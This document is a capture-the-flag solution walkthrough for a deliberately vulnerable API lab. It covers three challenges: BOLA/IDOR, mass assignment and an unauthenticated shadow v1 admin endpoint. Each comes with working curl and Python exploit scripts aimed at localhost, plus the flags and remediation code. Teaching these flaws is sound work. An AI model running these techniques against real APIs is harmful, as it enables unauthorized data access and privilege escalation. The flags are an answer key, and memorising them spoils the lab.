# SOLUTION.md — ID-Networkers Lab Walkthrough

> **SPOILER ALERT** — This document contains complete solutions for all three challenges.

---

## Challenge 1: The IDOR/BOLA

**Vulnerability:** Broken Object Level Authorization (BOLA) — OWASP API1:2023

### Explanation

The endpoint `GET /api/v2/user/{user_id}` checks whether the caller has a valid JWT (i.e., is logged in) but **never verifies** that the `{user_id}` in the path belongs to the authenticated session. Any authenticated user can read any other user's profile — including their `secret_note`.

### Step-by-Step

1. Log in as `john.doe` (password: `password123`).
2. Note that your profile is fetched from `/api/v2/user/2` (your `user_id` is `2`).
3. Change the URL to `/api/v2/user/1` — the admin's ID.
4. The response includes the admin's `secret_note`, which is the flag.

### Exploit — curl

```bash
# 1. Log in and capture the JWT
TOKEN=$(curl -s -X POST http://localhost:8000/api/v2/auth/login \
  -H "Content-Type: application/json" \
  -d '{"username":"john.doe","password":"password123"}' \
  | python3 -c "import sys,json; print(json.load(sys.stdin)['access_token'])")

# 2. BOLA — Access the admin's profile
curl -s http://localhost:8000/api/v2/user/1 \
  -H "Authorization: Bearer $TOKEN" | python3 -m json.tool
```

### Exploit — Python

```python
import requests

BASE = "http://localhost:8000"

# Login
r = requests.post(f"{BASE}/api/v2/auth/login", json={
    "username": "john.doe",
    "password": "password123"
})
token = r.json()["access_token"]
headers = {"Authorization": f"Bearer {token}"}

# BOLA: Enumerate user IDs
for uid in range(1, 5):
    r = requests.get(f"{BASE}/api/v2/user/{uid}", headers=headers)
    if r.ok:
        data = r.json()
        print(f"[User {uid}] {data['username']} — secret_note: {data['secret_note']}")
```

### Flag

```
FLAG{B0LA_1D0R_US3R_D4T4_L34K}
```

### Remediation

```python
# In the endpoint handler, add an ownership check:
@api_v2.get("/user/{user_id}")
async def get_user_profile(user_id: int, request: Request):
    current_uid = get_current_user_id(request)
    if user_id != current_uid:
        raise HTTPException(403, "You can only access your own profile")
    # ...
```

---

## Challenge 2: The Property Injector (BOPLA)

**Vulnerability:** Broken Object Property Level Authorization (Mass Assignment) — OWASP API3:2023

### Explanation

The `PATCH /api/v2/user/me` endpoint accepts a raw JSON body and maps it directly to the user record. The developer only blocks `id` and `password_hash` — but forgot to block `role` and `is_admin`. An attacker can inject these properties to escalate their privileges.

### Step-by-Step

1. Log in as `john.doe`.
2. View your profile — note `role: "user"` and `is_admin: false`.
3. Send a PATCH request with `{"role": "admin", "is_admin": true}`.
4. The API updates your record without filtering sensitive fields.
5. Access `GET /api/v2/admin/flag` — you now have admin privileges.

### Exploit — curl

```bash
# 1. Login
TOKEN=$(curl -s -X POST http://localhost:8000/api/v2/auth/login \
  -H "Content-Type: application/json" \
  -d '{"username":"john.doe","password":"password123"}' \
  | python3 -c "import sys,json; print(json.load(sys.stdin)['access_token'])")

# 2. Mass Assignment — inject admin properties
curl -s -X PATCH http://localhost:8000/api/v2/user/me \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"role": "admin", "is_admin": true}' | python3 -m json.tool

# 3. Access the admin flag
curl -s http://localhost:8000/api/v2/admin/flag \
  -H "Authorization: Bearer $TOKEN" | python3 -m json.tool
```

### Exploit — Python

```python
import requests

BASE = "http://localhost:8000"

# Login
r = requests.post(f"{BASE}/api/v2/auth/login", json={
    "username": "john.doe",
    "password": "password123"
})
token = r.json()["access_token"]
headers = {"Authorization": f"Bearer {token}"}

# Check current profile
print("[Before]", requests.get(f"{BASE}/api/v2/user/me", headers=headers).json())

# Mass Assignment: escalate privileges
r = requests.patch(f"{BASE}/api/v2/user/me", headers=headers, json={
    "role": "admin",
    "is_admin": True
})
print("[Patch]", r.json())

# Capture the flag
r = requests.get(f"{BASE}/api/v2/admin/flag", headers=headers)
print("[Flag]", r.json())
```

### Flag

```
FLAG{B0PLA_M4SS_4SS1GNM3NT_PWN3D}
```

### Remediation

```python
# Use an explicit allowlist instead of a blocklist:
@api_v2.patch("/user/me")
async def update_profile(request: Request, body: dict = Body(...)):
    uid = get_current_user_id(request)
    allowed = {"bio", "email"}  # Only these fields can be updated
    update_data = {k: v for k, v in body.items() if k in allowed}
    # ...
```

---

## Challenge 3: The Forgotten Ghost (BFLA + Shadow API)

**Vulnerabilities:**
- Broken Function Level Authorization (BFLA) — OWASP API5:2023
- Improper Inventory Management (Shadow API) — OWASP API9:2023

### Explanation

The production application uses `/api/v2/`, which requires JWT authentication. However, the old `/api/v1/` router is still mounted on the server — it just isn't listed in the Swagger documentation (`include_in_schema=False`). The legacy endpoint `GET /api/v1/admin/export-all` was originally meant for "internal use only" and has **zero authorization checks**.

### Discovery Techniques

1. **robots.txt** — `GET /robots.txt` reveals `Disallow: /api/v1/admin/export-all`.
2. **HTML Source** — The landing page footer contains a comment: `<!-- TODO: Remove references to the old v1 internal API before production launch -->`.
3. **API Description** — The Swagger `/docs` page mentions "Migrated to v2. Legacy v1 endpoints have been deprecated."
4. **Path Fuzzing** — Try common version prefixes: `/api/v0/`, `/api/v1/`, `/api/v3/`, etc.

### Step-by-Step

1. Check `/robots.txt` — notice the disallowed `/api/v1/` paths.
2. Probe `/api/v1/health` — confirms the legacy API is alive.
3. Access `GET /api/v1/admin/export-all` — no token needed.
4. The response dumps all user data and the flag.

### Exploit — curl

```bash
# 1. Discovery: check robots.txt
curl -s http://localhost:8000/robots.txt

# 2. Confirm v1 is alive
curl -s http://localhost:8000/api/v1/health | python3 -m json.tool

# 3. BFLA: hit the admin export with NO authentication
curl -s http://localhost:8000/api/v1/admin/export-all | python3 -m json.tool
```

### Exploit — Python

```python
import requests

BASE = "http://localhost:8000"

# Step 1: Discover shadow API via robots.txt
print("[robots.txt]")
print(requests.get(f"{BASE}/robots.txt").text)

# Step 2: Verify legacy API
print("[v1 health]", requests.get(f"{BASE}/api/v1/health").json())

# Step 3: Exploit BFLA — no auth required!
r = requests.get(f"{BASE}/api/v1/admin/export-all")
data = r.json()
print(f"[Flag] {data['flag']}")
print(f"[Exported {len(data['exported_users'])} users]")
for u in data["exported_users"]:
    print(f"  - {u['username']} ({u['role']}) — {u['secret_note']}")
```

### Flag

```
FLAG{SH4D0W_4P1_BFLA_G0TCHA}
```

### Remediation

```python
# 1. Remove or fully decommission deprecated API versions
# 2. If v1 must stay alive, enforce the same auth middleware:
@api_v1.get("/admin/export-all")
async def v1_admin_export(request: Request):
    uid = get_current_user_id(request)  # require auth
    user = get_user_by_id(uid)
    if not user or not user.get("is_admin"):
        raise HTTPException(403, "Admin only")
    # ...

# 3. Maintain an API inventory and audit all mounted routers
# 4. Never rely on "security by obscurity" (hiding from docs)
```

---

## Summary of All Flags

| # | Challenge | Flag |
|---|-----------|------|
| 1 | BOLA / IDOR | `FLAG{B0LA_1D0R_US3R_D4T4_L34K}` |
| 2 | BOPLA / Mass Assignment | `FLAG{B0PLA_M4SS_4SS1GNM3NT_PWN3D}` |
| 3 | BFLA + Shadow API | `FLAG{SH4D0W_4P1_BFLA_G0TCHA}` |

---

*Good luck, and hack responsibly.*
